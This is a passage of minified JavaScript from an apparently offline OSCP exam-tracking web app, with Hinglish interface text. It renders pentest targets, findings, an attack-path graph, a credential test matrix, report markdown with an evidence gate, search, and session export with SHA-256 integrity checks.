 const done=t.findings.filter(f=>f.confidence==='exploited').length,high=t.findings.filter(f=>f.confidence==='high').length;$('#wsMetrics').innerHTML=`<div><div class="opsMetric">${t.findings.length}</div><div class="opsMetricLabel">findings</div></div><div><div class="opsMetric">${high}</div><div class="opsMetricLabel">high signal</div></div><div><div class="opsMetric">${done}</div><div class="opsMetricLabel">exploited</div></div><div><div class="opsMetric">${t.path.length}</div><div class="opsMetricLabel">path steps</div></div>`
}
['wsRole','wsStage','wsIP','wsHost','wsConfidence'].forEach(id=>{$('#'+id).onchange=()=>{const t=activeTarget();if(!t)return;const requestedStage=$('#wsStage').value;if(id==='wsStage'&&requestedStage==='complete'){const miss=evidenceMissing(t);if(miss.length){alert('Evidence gate poora nahi hua. Missing:\n- '+miss.join('\n- '));$('#wsStage').value=t.stage;return}}t.role=$('#wsRole').value;t.stage=requestedStage;t.ip=$('#wsIP').value;t.host=$('#wsHost').value;t.confidence=$('#wsConfidence').value;t.updated=Date.now();saveTargets();renderWorkspace();renderGraph()}});
$$('.wsNext').forEach(x=>x.onchange=()=>{const t=activeTarget();if(t){t.next[+x.dataset.i]=x.value;saveTargets();x.defaultValue=x.value}});
$('#wsNotes').onchange=()=>{const t=activeTarget();if(t){t.notes=$('#wsNotes').value;saveTargets();$('#wsNotes').defaultValue=$('#wsNotes').value}};
$('#addFinding').onclick=()=>{const t=activeTarget(),title=$('#findingTitle').value.trim();if(!t||!title)return;t.findings.push({title,tag:$('#findingTag').value.trim(),confidence:$('#findingConfidence').value,created:Date.now()});$('#findingTitle').value='';$('#findingTag').value='';saveTargets();renderWorkspace();renderGraph()};
$('#addPath').onclick=()=>{const t=activeTarget(),label=$('#pathLabel').value.trim();if(!t||!label)return;t.path.push({label,type:$('#pathType').value,result:'observed',created:Date.now()});$('#pathLabel').value='';saveTargets();renderWorkspace();renderGraph()};
$('#workspaceAddTarget').onclick=()=>{const t=newTarget();targets.push(t);activeTargetId=t.id;saveTargets();renderTargets();renderWorkspace()};
$('#openReportForTarget').onclick=()=>{switchView('reportsView');renderReport()};

function renderActiveSummary(){const box=$('#activeTargetSummary'),t=activeTarget();if(!box)return;if(!t){box.textContent='Koi active target nahi hai. Workspace me ek add/select karo.';return}const rec=recommendActions(t)[0],review=t.report?.reviewNeeded?'<span class="chip" style="border-color:var(--warn);color:var(--warn)">REPORT REVIEW KARO</span>':'';box.innerHTML=`<div class="row" style="justify-content:space-between"><div><b>${esc(targetLabel(t))}</b> · ${esc(t.role)} · ${esc(t.stage)} <span class="conf ${confClass(t.confidence)}">${esc(confLabel(t.confidence))}</span> ${review}</div><button class="btn" id="goActiveWorkspace">Workspace kholo →</button></div><div class="muted" style="margin-top:6px">${rec?`Agla step: ${esc(rec.title)} — ${esc(rec.why)}`:'Abhi koi recommendation nahi hai.'}</div>`;$('#goActiveWorkspace').onclick=()=>switchView('workspaceView')}

function renderCredentialMatrix(){
 const head=$('#credHead'),body=$('#credBody'),t=activeTarget();if(!head||!body)return;$('#credTarget').value=t?.id||'';head.innerHTML='<th>Credential</th><th>Type</th><th>Scope</th><th>Secret</th><th>Source</th>'+V7_SERVICES.map(s=>`<th>${s}</th>`).join('')+'<th></th>';
 if(!credentials.length){body.innerHTML='<tr><td colspan="14" class="muted">Abhi koi credential nahi hai.</td></tr>';return}
 body.innerHTML=credentials.map(c=>{const secret=sessionCredentialSecrets[c.id]||c.secret||'';return`<tr data-cid="${esc(c.id)}"><td><b>${esc(c.user)}</b></td><td>${esc(c.type)}</td><td>${esc(c.scope)}</td><td>${secret?`<span title="Is credential ka secret maujood hai (value jaan-boojh kar nahi dikhayi gayi)">${'•'.repeat(Math.min(12,Math.max(6,secret.length)))}</span>`:'—'}</td><td>${esc(targetLabel(targets.find(x=>x.id===c.sourceTarget)))}</td>${V7_SERVICES.map(s=>{const k=(t?.id||'none')+'|'+s,raw=c.checks?.[k],st=V7_MATRIX_STATES.includes(raw)?raw:'untested';return`<td><button class="mstat m-${st}" data-cid="${esc(c.id)}" data-svc="${s}" title="Status badalne ke liye click karo: ${st}">${st}</button></td>`}).join('')}<td><button class="btn bad credDel" data-cid="${esc(c.id)}">×</button></td></tr>`}).join('');
 $$('.mstat').forEach(b=>b.onclick=()=>{if(!t)return;const c=credentials.find(x=>x.id===b.dataset.cid),k=t.id+'|'+b.dataset.svc,cur=c.checks[k]||'untested';c.checks[k]=V7_MATRIX_STATES[(V7_MATRIX_STATES.indexOf(cur)+1)%V7_MATRIX_STATES.length];if(['valid','admin'].includes(c.checks[k])){t.signals=[...new Set([...(t.signals||[]),'creds'])];t.status.creds=true}saveOps();saveTargets();renderCredentialMatrix();renderWorkspace()});
 $$('.credDel').forEach(b=>b.onclick=()=>{if(confirm('Ye credential record delete karun?')){credentials=credentials.filter(x=>x.id!==b.dataset.cid);delete sessionCredentialSecrets[b.dataset.cid];saveOps();renderCredentialMatrix()}});
 $('#credMatrixHint').textContent=t?`Matrix destination: ${targetLabel(t)}. Status har credential × target × service ke hisaab se store hota hai.`:'Pehle target select/add karo.'
}
$('#showAddCred').onclick=()=>{$('#addCredCard').style.display=$('#addCredCard').style.display==='none'?'block':'none'};
$('#addCredential').onclick=()=>{const user=$('#credUser').value.trim();if(!user)return;const id=crypto.randomUUID?crypto.randomUUID():Date.now()+'-'+Math.random(),secret=$('#credSecret').value;credentials.push({id,user,type:$('#credType').value,scope:$('#credScope').value,sourceTarget:$('#credSource').value,secret:persistSecrets?secret:'',checks:{},notes:'',created:Date.now()});sessionCredentialSecrets[id]=secret;$('#credUser').value='';$('#credSecret').value='';saveOps();renderCredentialMatrix();toast('Credential add ho gaya')};

function renderGraph(){
 const svg=$('#attackGraph'),t=activeTarget();if(!svg)return;if(!t){svg.setAttribute('width','700');svg.innerHTML='<text x="25" y="50" class="graphText">Koi active target nahi.</text>';return}$('#graphTarget').value=t.id;
 const nodes=[{label:targetLabel(t),type:'target',result:'validated'},...(t.path||[])],w=190,gap=55,x0=30,y=90,width=Math.max(760,x0+nodes.length*(w+gap)+30);svg.setAttribute('width',width);svg.setAttribute('height',260);svg.setAttribute('viewBox',`0 0 ${width} 260`);
 let s='<defs><marker id="arrow" markerWidth="10" markerHeight="7" refX="9" refY="3.5" orient="auto"><polygon points="0 0,10 3.5,0 7" fill="#61758e"/></marker></defs>';
 nodes.forEach((n,i)=>{const x=x0+i*(w+gap),dead=n.result==='dead-end',done=['success','validated'].includes(n.result);if(i){const px=x0+(i-1)*(w+gap)+w;s+=`<line x1="${px}" y1="${y+35}" x2="${x-9}" y2="${y+35}" class="graphEdge"/>`}/* #457: the full label survives as a <title> tooltip — text past 50 chars used to vanish with no way to read it. */s+=`<g><title>${esc(String(n.label||''))} — ${esc(n.type||'')} · ${esc(n.result||'')}</title><rect x="${x}" y="${y}" rx="10" ry="10" width="${w}" height="70" class="graphNode ${dead?'dead':done?'done':''}"/>`;const label=String(n.label||'').slice(0,25),line2=String(n.label||'').slice(25,50);s+=`<text x="${x+12}" y="${y+27}" class="graphText">${esc(label)}</text>${line2?`<text x="${x+12}" y="${y+45}" class="graphText">${esc(line2)}</text>`:''}<text x="${x+12}" y="${y+61}" class="graphText" style="fill:#8ea0b5;font-size:10px">${esc(n.type||'')} · ${esc(n.result||'')}</text></g>`});svg.innerHTML=s;$('#graphTranscript').innerHTML=t.path.length?t.path.map((p,i)=>`<div>${i+1}. <b>${esc(p.type)}</b> → ${esc(p.label)} <span class="chip">${esc(p.result)}</span></div>`).join(''):'Abhi koi path record nahi hai. Workspace me steps add karo.'
}

function evidenceClaims(t){return window.OSCP_UTILS.evidenceClaims(t)}
function requiredEvidence(t){return window.OSCP_UTILS.requiredEvidence(t)}
function evidenceMissing(t){return window.OSCP_UTILS.evidenceMissing(t)}
function renderGate(root,t){if(!root||!t)return;const required=new Set(requiredEvidence(t).map(([k])=>k));root.innerHTML=V7_EVIDENCE.map(([k,l])=>`<label class="gateItem ${t.evidence?.[k]?'ok':'miss'}"><input type="checkbox" data-ev="${k}" ${t.evidence?.[k]?'checked':''}> ${esc(l)}${required.has(k)?' <span class="tiny">(claimed access ke liye zaroori)</span>':''}</label>`).join('');root.querySelectorAll('[data-ev]').forEach(x=>x.onchange=()=>{t.evidence[x.dataset.ev]=x.checked;saveTargets();renderWorkspace();renderReport();renderSubmission()})}
function syncReportFields(t){if(!t)return;[['rTitle','title'],['rFoothold','foothold'],['rPrivesc','privesc'],['rCommands','commands'],['rScreens','screens'],['rRemediation','remediation']].forEach(([id,k])=>{const el=$('#'+id);el.value=t.report[k]||'';el.defaultValue=el.value})}
function controlPanelMarkdown(t){const check=window.OSCP_UTILS?.controlPanelCheck?.(t,t.report?.controlPanelObjectives||'');if(!check||!check.hasList)return'No Exam Control Panel objective list pasted — the evidence gate below only checks objectives claimed in this app. Paste the list in Evidence & Report to check claimed objectives against it.';const unclaimed=new Set(check.unclaimed.map(l=>l.raw));const lines=check.lines.map(l=>`- ${l.raw} — ${l.kind==='other'?'listed — not auto-matched, check manually':(unclaimed.has(l.raw)?'NOT YET CLAIMED':'claimed')}`).join('\n');const extra=check.claimedNotListed.length?`\n\n> **Claimed here but NOT in the pasted Control Panel list:** ${check.claimedNotListed.join(', ')} — check the Control Panel before trusting the claim.` :'';return lines+extra}
function reportMarkdown(t){const creds=credentials.filter(c=>c.sourceTarget===t.id).map(c=>`- ${c.user} (${c.type}, ${c.scope}) — source: ${targetLabel(t)}`).join('\n')||'- None recorded from this target';const finds=t.findings.map(f=>`- **${f.title}** — ${confLabel(f.confidence)} ${f.tag||''}`).join('\n')||'- None recorded';const path=t.path.map((p,i)=>`${i+1}. **${p.type}** — ${p.label} (${p.result})`).join('\n')||'1. Not recorded';const miss=evidenceMissing(t);return`# ${t.report.title||targetLabel(t)+' — OSCP Target'}\n\n## Target\n\n- **IP:** ${t.ip||''}\n- **Hostname:** ${t.host||''}\n- **Role:** ${t.role}\n- **Stage:** ${t.stage}\n\n## Enumeration / Key Findings\n\n${finds}\n\n## Foothold\n\n${t.report.foothold||'Not recorded — fill in before submitting'}\n\n## Privilege Escalation\n\n${t.report.privesc||'Not recorded — fill in before submitting'}\n\n## Attack Path\n\n${path}\n\n## Exact Commands / Reproduction\n\n\`\`\`text\n${t.report.commands||'Not recorded — fill in before submitting'}\n\`\`\`\n\n## Credential Material Discovered\n\n${creds}\n\n## Evidence / Screenshots\n\n${t.report.screens||'Not recorded — fill in before submitting'}\n\n## Remediation Notes\n\n${t.report.remediation||'Not recorded — fill in before submitting'}\n\n## Control Panel objectives (pasted)\n\n${controlPanelMarkdown(t)}\n\n## Evidence Gate\n\n${V7_EVIDENCE.map(([k,l])=>`- [${t.evidence?.[k]?'x':' '}] ${l}`).join('\n')}\n\n${miss.length?`> **NOT REPORT-READY:** ${miss.join('; ')}`:'> **Evidence gate satisfied for currently claimed objectives.**'}\n`}
function renderReport(){const t=activeTarget();if(!t)return;$('#reportTarget').value=t.id;syncReportFields(t);const review=$('#rNeedsReview'),reviewStatus=$('#reportReviewStatus');if(review)review.checked=!!t.report.reviewNeeded;if(reviewStatus){reviewStatus.textContent=t.report.reviewNeeded?'⚠ Report review chahiye':'✓ Review flag clear hai';reviewStatus.className='chip '+(t.report.reviewNeeded?'warn':'good')}renderGate($('#reportGate'),t);const miss=evidenceMissing(t);const reviewWarn=t.report.reviewNeeded?'<div class="rec p2"><b>Report review flag ON hai.</b><br><span class="tiny">Final export se pehle commands, screenshots aur narrative phir se padho.</span></div>':'';$('#reportGateSummary').innerHTML=reviewWarn+(miss.length?`<div class="rec p1"><b>Claimed-objective evidence adhoora hai.</b><br>${miss.map(esc).join('<br>')}<br><span class="tiny">Sirf wahi objectives mark karo jo sach me achieve kiye; Exam Control Panel hi authoritative hai.</span></div>`:'<div class="rec p1" style="border-left-color:var(--good)"><b>Abhi claimed objectives ke liye evidence gate poora hai.</b><br><span class="tiny">Har target objective aur point value ke liye Exam Control Panel hi authoritative hai.</span></div>');renderControlPanelCheck(t);$('#reportPreview').value=reportMarkdown(t);$('#reportPreview').defaultValue=$('#reportPreview').value;}
/* R2 #912 (3 Dec 2026): check claimed objectives against the PASTED Exam
   Control Panel list, not against the app's own claims. The textarea is
   only re-synced when it is not focused, so typing is never clobbered by
   a re-render; the status line is the live verdict. */
function renderControlPanelCheck(t){const ta=$('#controlPanelObjectives'),st=$('#controlPanelObjectivesStatus');if(ta&&document.activeElement!==ta){ta.value=t.report?.controlPanelObjectives||'';ta.defaultValue=ta.value}if(!st)return;const check=window.OSCP_UTILS?.controlPanelCheck?.(t,t.report?.controlPanelObjectives||'');st.replaceChildren();const line=(label,text)=>{const d=document.createElement('div');if(label){const b=document.createElement('b');b.textContent=label;d.append(b,document.createTextNode(' '))}if(text)d.append(document.createTextNode(text));return d};if(!check||!check.hasList){const d=document.createElement('div');d.className='tiny';d.textContent='Control Panel list paste nahi ki — gate sirf tumhare khud claimed objectives check karta hai. Is circularity ko todne ke liye upar list paste karo.';st.append(d);return}st.append(line('',check.lines.length+' pasted objective(s)'));if(check.unclaimed.length)st.append(line('Abhi claim nahi kiye:',check.unclaimed.map(l=>l.raw).join('; ')));if(check.claimedNotListed.length)st.append(line('Yahan claim kiye par pasted list me nahi hain:',check.claimedNotListed.join(', ')+' — check the Control Panel before trusting the claim.'));if(check.other.length)st.append(line('Listed hain, auto-match nahi hue (manually check karo):',check.other.map(l=>l.raw).join('; ')));if(!check.unclaimed.length&&!check.claimedNotListed.length){const d=document.createElement('div');const b=document.createElement('b');b.textContent='Saare pasted local/proof objectives claimed hain, aur har claimed objective pasted list me hai.';d.append(b);st.append(d)}}
$('#controlPanelObjectives').oninput=()=>{const t=activeTarget();if(!t)return;t.report.controlPanelObjectives=$('#controlPanelObjectives').value;clearTimeout(reportDebounce);reportDebounce=setTimeout(()=>{saveTargets();renderReport()},250)};
['rTitle','rFoothold','rPrivesc','rCommands','rScreens','rRemediation'].forEach(id=>{$('#'+id).oninput=()=>{const t=activeTarget();if(!t)return;const key={rTitle:'title',rFoothold:'foothold',rPrivesc:'privesc',rCommands:'commands',rScreens:'screens',rRemediation:'remediation'}[id];t.report[key]=$('#'+id).value;clearTimeout(reportDebounce);reportDebounce=setTimeout(()=>{saveTargets();renderReport()},250)}});
$('#rNeedsReview').onchange=()=>{const t=activeTarget();if(!t)return;t.report.reviewNeeded=$('#rNeedsReview').checked;saveTargets();renderReport();renderActiveSummary()};
$('#generateReport').onclick=renderReport;$('#copyReport').onclick=async()=>{const ok=await copyText($('#reportPreview').value);setCopyStatus($('#copyReport'),ok,'Report copy ho gaya','Copy blocked ho gaya');toast(ok?'Report copy ho gaya':'Copy blocked ho gaya')};
function downloadText(name,text,type='text/plain'){const a=document.createElement('a');a.href=URL.createObjectURL(new Blob([text],{type}));a.download=name;a.click();setTimeout(()=>URL.revokeObjectURL(a.href),500)}
const stampFile=()=>new Date().toISOString().slice(0,16).replace(/[-:T]/g,'');
$('#downloadReport').onclick=()=>{const t=activeTarget();if(!t)return;const safe=(t.host||t.ip||'target').replace(/[^a-z0-9_-]+/gi,'_');downloadText(`OSCP-${safe}-report-${stampFile()}.md`,reportMarkdown(t),'text/markdown')};
$('#downloadAllReports').onclick=()=>{if(!targets.length)return;const bundle=targets.map(t=>reportMarkdown(t)).join('\n\n---\n\n');downloadText('OSCP-all-targets-report-'+stampFile()+'.md',bundle,'text/markdown')};

function toggleFavorite(anchor){favorites=favorites.includes(anchor)?favorites.filter(x=>x!==anchor):[...favorites,anchor];saveOps();/* #966: pin buttons + favorites list update even when the search view is not the one re-rendering. */$$('[data-pin]').forEach(b=>{if(b.dataset.pin===anchor)b.textContent=(favorites.includes(anchor)?'★':'☆')+' Pin karo'});renderFavorites();if($('#searchView')?.classList.contains('active'))renderSearch($('#globalSearch').value)}
/* R2-510: a favourited anchor removed in a new version used to vanish silently
   while the favourite stayed stored. It now renders as a dead row so the user
   can see it and remove it. */
function renderFavorites(){const root=$('#favoriteList');if(!root)return;const items=favorites.map(a=>{const indexed=SEARCH_ITEMS.find(x=>x.anchor===a);if(indexed)return indexed;const el=document.getElementById(a);if(!el)return{anchor:a,missing:true,title:a,tags:[]};return{anchor:a,title:(el.querySelector?.('summary')?.textContent||el.textContent||a).replace(/\s+/g,' ').trim().slice(0,120),tags:[]}});root.innerHTML=items.length?items.map(x=>`<div class="favorite"><div><b>${esc(x.title)}</b><div class="tiny">${x.missing?'Is version me ab nahi hai — neeche se remove karo':esc((x.tags||[]).slice(0,4).join(' '))}</div></div><div>${x.missing?'':'<button class="btn favOpen" data-a="'+esc(x.anchor)+'">Kholo</button>'}<button class="btn bad favRemove" data-a="${esc(x.anchor)}">×</button></div></div>`).join(''):'<div class="muted">Useful search results pin karo, wo yahan rahenge.</div>';$$('.favOpen').forEach(b=>b.onclick=()=>openRef(b.dataset.a));$$('.favRemove').forEach(b=>b.onclick=()=>toggleFavorite(b.dataset.a))}
/* #496/#499/#502/#504: single live renderSearch; owns the reference-ready
   loading state ("Preparing…" — never a false "No match"); empty container
   on zero results; no ranking score; same role/tabindex as show-more rows. */
function renderSearch(q){q=q||'';let clean=String(q).trim();
 if(!clean||!normCore(clean)){$('#searchStats').textContent='Tag, port, error, privilege, tool, ya clue type karo.';$('#searchResults').replaceChildren();return}
 if(!window.OSCP_REFERENCE_READY){ensureSearchItems();$('#searchStats').textContent='Search ke liye embedded reference taiyaar ho raha hai…';const loading=document.createElement('div');loading.className='card muted';loading.textContent='Offline methodology index ek baar load ho raha hai. Ready hote hi tumhari query apne aap chalegi.';$('#searchResults').replaceChildren(loading);return}
 const _lim=window.OSCP_SEARCH_CORE?.SEARCH_RESULT_LIMIT||60;
 const _all=ensureSearchItems().map(x=>({...x,score:fuzzyScore(x,clean)})).filter(x=>x.score>0).sort((a,b)=>b.score-a.score);
 const _total=_all.length; /* #869: count before slicing */
 let scored=_all.slice(0,_lim);
 const _long=clean.split(/\\s+/).filter(Boolean).length>8;
 /* #857: a tag that names exactly one section opens it directly. */
 const bindTags=()=>$$('[data-tag]').forEach(c=>c.onclick=()=>{const tag=c.dataset.tag;const hits=ensureSearchItems().filter(x=>(x.tags||[]).includes(tag));if(hits.length===1){openRef(hits[0].anchor);return}$('#globalSearch').value=tag;renderSearch(tag)});
 $('#searchStats').textContent=(_total?_total>_lim?`Dikha raha hai ${_lim} / ${_total} matches, query: "${clean}" — query chhoti karo`:`${_total} best matches, query: "${clean}"`:`Koi match nahi, query: "${clean}"`)+(_long?' — pehle 8 terms score hue; poora error Output Analyzer me paste karo':'');
 if(!_total){ /* #868: zero results get help, not an empty list. */
   const firstTok=clean.split(/\s+/)[0].toLowerCase();
   const tags=[...new Set(ensureSearchItems().flatMap(x=>x.tags||[]))].filter(t=>t.toLowerCase().includes(firstTok)).slice(0,6);
   $('#searchResults').innerHTML=`<div class="card"><b>Koi result nahi, query: "${esc(clean)}".</b><div class="muted" style="margin:6px 0">${tags.length?'Sabse paas ke tags: '+tags.map(t=>`<button class="chip click" type="button" data-tag="${esc(t)}">${esc(t)}</button>`).join(' '):'Chhota term, port number, ya [TAG:NAME] tag try karo.'}</div><div class="row"><button class="btn zeroGoto" data-goto="serviceRouterView" type="button">Service Router →</button><button class="btn zeroGoto" data-goto="methodTreesView" type="button">Method Trees →</button></div></div>`;
   $$('.zeroGoto').forEach(b=>b.onclick=()=>switchView(b.dataset.goto));bindTags();return}
 $('#searchResults').innerHTML=scored.map(x=>{const snip=window.OSCP_SEARCH_CORE?.snippetFor?window.OSCP_SEARCH_CORE.snippetFor(x.text,clean):'';const raw=x.text.replace(/\s+/g,' ').trim();const tok=clean.split(/\s+/)[0].toLowerCase(),at=raw.toLowerCase().indexOf(tok);const fb=at<0?(raw.length>200?raw.slice(0,200)+'…':raw):(at>80?'…':'')+raw.slice(Math.max(0,at-80),at+120)+(at+120<raw.length?'…':'');const shown=snip||fb,e2=esc(shown),tk=esc(clean.split(/\s+/)[0]||''),p=tk?e2.toLowerCase().indexOf(tk.toLowerCase()):-1;const html=p>=0?e2.slice(0,p)+'<mark>'+e2.slice(p,p+tk.length)+'</mark>'+e2.slice(p+tk.length):e2;return`<div class="result" role="option" tabindex="-1"><div class="row" style="justify-content:space-between"><div class="resultTitle">${esc(x.title)}</div><div><button class="btn pinRef" data-pin="${esc(x.anchor)}">${favorites.includes(x.anchor)?'★':'☆'} Pin karo</button></div></div><div class="chips">${(x.tags||[]).slice(0,8).map(t=>`<button class="chip click" type="button" data-tag="${esc(t)}">${esc(t)}</button>`).join('')}</div><div class="resultText">${html}</div><button class="btn" data-open="${esc(x.anchor)}" ${x.view?`data-view="${esc(x.view)}"`:''}>${x.view?'View kholo →':'Full reference me kholo →'}</button></div>`}).join('');
 $$('[data-open]').forEach(b=>b.onclick=()=>{if(b.dataset.view){switchView(b.dataset.view);const el=document.getElementById(b.dataset.open);if(el&&b.dataset.open!==b.dataset.view)el.scrollIntoView({block:'start'});return}openRef(b.dataset.open)});
 bindTags();$$('[data-pin]').forEach(b=>b.onclick=()=>toggleFavorite(b.dataset.pin))}


/* #514-#523: `oscp:` keys are user state; they ride in the session payload
   under `oscpColon`. The multi-tab claim is coordination state, excluded. */
/* #666: direct localStorage use is intentional — enumerates every `oscp:`
   key, which no guard helper does (same for the loops below). */
function oscpColonState(){const out={};try{for(let i=0;i<localStorage.length;i++){const k=localStorage.key(i);if(k&&k.startsWith('oscp:')&&k!=='oscp:tab-claim:v34')out[k]=localStorage.getItem(k)||''}}catch(e){}return out}
function sessionPayload(includeSecrets=false){const tg=targets.map(t=>({...t,creds:includeSecrets?(sessionSecrets[t.id]||t.creds||''):''}));const cr=credentials.map(c=>({...c,secret:includeSecrets?(sessionCredentialSecrets[c.id]||c.secret||''):''}));const set={...settings,PASSWORD:includeSecrets?settings.PASSWORD:''};return{app:'OSCP-Exam-OS',version:SESSION_SCHEMA_VERSION,exported:new Date().toISOString(),targets:tg,credentials:cr,favorites,settings:set,persistSecrets:false,activeTargetId,preflight:preflightData,
 /* #513: the clock-restore safety net must survive a profile loss. */
 lastExamStart:safeStoredJSON(STORE+'lastExamStart',null),
 /* #527: credential×service test history (lockout protection) is part of
    the session, or a restore silently re-marks everything untested. */
 credTested:safeStoredJSON(STORE+'credTested',{}),
 /* Banked checklist records travel with the session, not just the browser. */
 bankChecklist:safeStoredJSON(STORE+'bankChecklist',{}),
 /* #526: the stuck log is part of the session's exam signal. */
 stuckLog:safeStoredJSON(STORE+'stuckLog',[]),
 oscpColon:oscpColonState()}}
async function sha256Text(text){
 if(!globalThis.crypto?.subtle)throw new Error('SHA-256 integrity ke liye is browser context me Web Crypto chahiye');
 const digest=await crypto.subtle.digest('SHA-256',new TextEncoder().encode(String(text??'')));
 return [...new Uint8Array(digest)].map(b=>b.toString(16).padStart(2,'0')).join('');
}
function backupCanonicalText(obj){
 if(!obj||typeof obj!=='object'||Array.isArray(obj))throw new Error('Backup payload ek JSON object hona chahiye');
 const clone={...obj};delete clone.integrity;return JSON.stringify(clone);
}
async function withBackupIntegrity(obj){
 if(!globalThis.crypto?.subtle)return obj;
 const digest=await sha256Text(backupCanonicalText(obj));
 return {...obj,integrity:{algorithm:'SHA-256',digest}};
}
async function verifyBackupIntegrity(obj){
 const meta=obj?.integrity;
 if(meta===undefined)return{present:false,ok:true,digest:''};
 if(!meta||typeof meta!=='object'||Array.isArray(meta)||meta.algorithm!=='SHA-256'||!/^[a-f0-9]{64}$/i.test(String(meta.digest||'')))throw new Error('Backup integrity metadata invalid hai');
 if(!globalThis.crypto?.subtle)throw new Error('Backup me SHA-256 integrity metadata hai par Web Crypto available nahi hai');
 const actual=await sha256Text(backupCanonicalText(obj));
 if(actual.toLowerCase()!==String(meta.digest).toLowerCase())throw new Error('Backup SHA-256 integrity check fail — file truncated ya modified ho sakti hai');
 return{present:true,ok:true,digest:actual};
}
async function currentStateFingerprint(){
 const payload={...sessionPayload(false)};delete payload.exported;delete payload.integrity;
 return sha256Text(JSON.stringify(payload));
}
let externalBackupMeta=safeStoredRecord(STORE+'lastExternalBackup',{at:0,kind:''});
function renderExternalBackupFreshness(){
 const el=$('#backupFreshness');if(!el)return;
 const at=Number(externalBackupMeta?.at)||0,kind=String(externalBackupMeta?.kind||'backup');
 if(!at){el.textContent='External backup: is browser profile me abhi koi record nahi hai.';el.dataset.state='warn';return}
 const age=Math.max(0,Date.now()-at),minutes=Math.floor(age/60000),when=new Date(at).toLocaleString();
 el.textContent='Aakhri external '+kind+' backup: '+when+(minutes<1?' · abhi-abhi':minutes<60?' · '+minutes+'m pehle':' · '+Math.floor(minutes/60)+'h pehle');
 el.dataset.state=age>2*60*60*1000?'warn':'good';
}
function markExternalBackup(kind){externalBackupMeta={at:Date.now(),kind:String(kind||'session')};safeStoreSet(STORE+'lastExternalBackup',JSON.stringify(externalBackupMeta));renderExternalBackupFreshness()}
$('#exportSession').onclick=async()=>{try{const payload=await withBackupIntegrity(sessionPayload(false));downloadText('oscp-session-'+stampFile()+'.json',JSON.stringify(payload,null,2),'application/json');markExternalBackup('secret-free session');toast(payload.integrity?'Secret-free session export ho gaya · SHA-256 embedded hai':'Secret-free session export ho gaya · Web Crypto available nahi, checksum chhoda gaya')}catch(err){alert('Session export fail ho gaya: '+err.message)}};
$('#copySessionJson').onclick=async()=>{try{const payload=await withBackupIntegrity(sessionPayload(false)),json=JSON.stringify(payload,null,2);/* R2-561: multi-hundred-KB clipboard copies can fail silently; warn first. */
 if(json.length>524288&&!confirm('Session JSON '+(json.length/1048576).toFixed(1)+' MB ka hai — kuch browsers me clipboard copy fail ho sakta hai. Phir bhi copy karun? (Export secret-free session hi reliable backup hai.)'))return;const ok=await copyText(json);setCopyStatus($('#copySessionJson'),ok,payload.integrity?'Recovery JSON copy ho gaya · SHA-256 embedded hai':'Recovery JSON copy ho gaya · checksum available nahi hai','Copy blocked — iske badle Export secret-free session use karo');toast(ok?(payload.integrity?'Recovery JSON copy ho gaya · SHA-256 embedded hai':'Recovery JSON copy ho gaya · checksum available nahi hai'):'Copy blocked — iske badle Export secret-free session use karo')}catch(err){alert('Recovery copy fail ho gaya: '+err.message)}};
$('#stateFingerprintBtn').onclick=async()=>{const b=$('#stateFingerprintBtn'),out=$('#stateFingerprint');if(!b||!out)return;b.disabled=true;out.textContent='SHA-256 calculate ho raha hai…';try{const timeout=new Promise((_,rej)=>setTimeout(()=>rej(new Error('time out ho gaya — phir try karo')),10000));out.textContent='SHA-256 '+await Promise.race([currentStateFingerprint(),timeout])}catch(err){out.textContent='Available nahi: '+err.message}finally{b.disabled=false}};
$('#importPreflight').onchange=async e=>{const f=e.target.files[0];if(!f)return;try{assertImportFileSize(f,'Preflight JSON');const d=JSON.parse(await f.text());if(!d||!Array.isArray(d.tools)||!d.tools.every(x=>x&&typeof x.tool==='string'))throw new Error('Preflight ek object hona chahiye jisme tools array ho; har entry me string tool chahiye');preflightData=d;saveOps();renderCorePreflight();toast('Preflight import ho gaya')}catch(err){alert('Invalid preflight JSON: '+(err&&err.message?err.message:err))}};
function renderCorePreflight(){const root=$('#preflightBody'),sum=$('#preflightSummary');if(!root||!sum)return;if(!preflightData||!Array.isArray(preflightData.tools)){root.replaceChildren();sum.textContent='Koi preflight import nahi hua.';return}const core=preflightData.tools.filter(x=>(x.priority||'core')==='core'),coreMiss=core.filter(x=>!x.present).length,allMiss=preflightData.tools.filter(x=>!x.present).length;sum.textContent=`core ${core.length-coreMiss}/${core.length} · saare ${preflightData.tools.length-allMiss}/${preflightData.tools.length} commands mile · generated ${preflightData.generated||'unknown'}`;root.innerHTML=preflightData.tools.map(x=>`<tr><td>${esc(x.tool)}</td><td>${esc(x.priority||'legacy')}</td><td>${x.present?'✅ maujood hai':'❌ missing hai'}</td><td>${esc(x.version||x.path||'')}</td></tr>`).join('')}
function renderSessionStats(){renderExternalBackupFreshness();const s=$('#sessionStats');if(s)s.textContent=`${targets.length} targets · ${credentials.length} credentials · ${favorites.length} favorites · ${targets.reduce((n,t)=>n+(t.path?.length||0),0)} attack-path steps · ${targets.reduce((n,t)=>n+(t.findings?.length||0),0)} findings · ${Object.keys(safeStoredRecord(STORE+'bankChecklist',{})).length} banked flags · ${evidenceVault.length} vault entries · ${safeStoredArray('oscp_v16_attemptLedger').length} failed reference jumps`;const st=$('#storageSummary');if(st)st.innerHTML=`<div class="row"><div><div class="opsMetric">${targets.length}</div><div class="opsMetricLabel">targets</div></div><div><div class="opsMetric">${credentials.length}</div><div class="opsMetricLabel">credentials</div></div><div><div class="opsMetric">${favorites.length}</div><div class="opsMetricLabel">pins</div></div><div><div class="opsMetric">${preflightData?.tools?.length||0}</div><div class="opsMetricLabel">preflight tools</div></div></div>`}
$('#clearV7Ops').onclick=()=>{if(!confirm('Is browser se SAARA operations state CLEAR karun?\n\nClear hoga: targets, credentials, favorites, preflight, active target, exam clock, evidence + stuck timers, bank checklist, credential test history, strategy progress (AD winning steps samet), rule lock, evidence vault, snapshots, board/guard/expert settings, revert + submission state, settings, attempt ledger, migration log, backup record, work-state, quick notes aur fatigue state. Secret persistence off ho jayega.\n\nPehle ek secret-free recovery snapshot banega.'))return;snapshotNow('operations state clear karne se 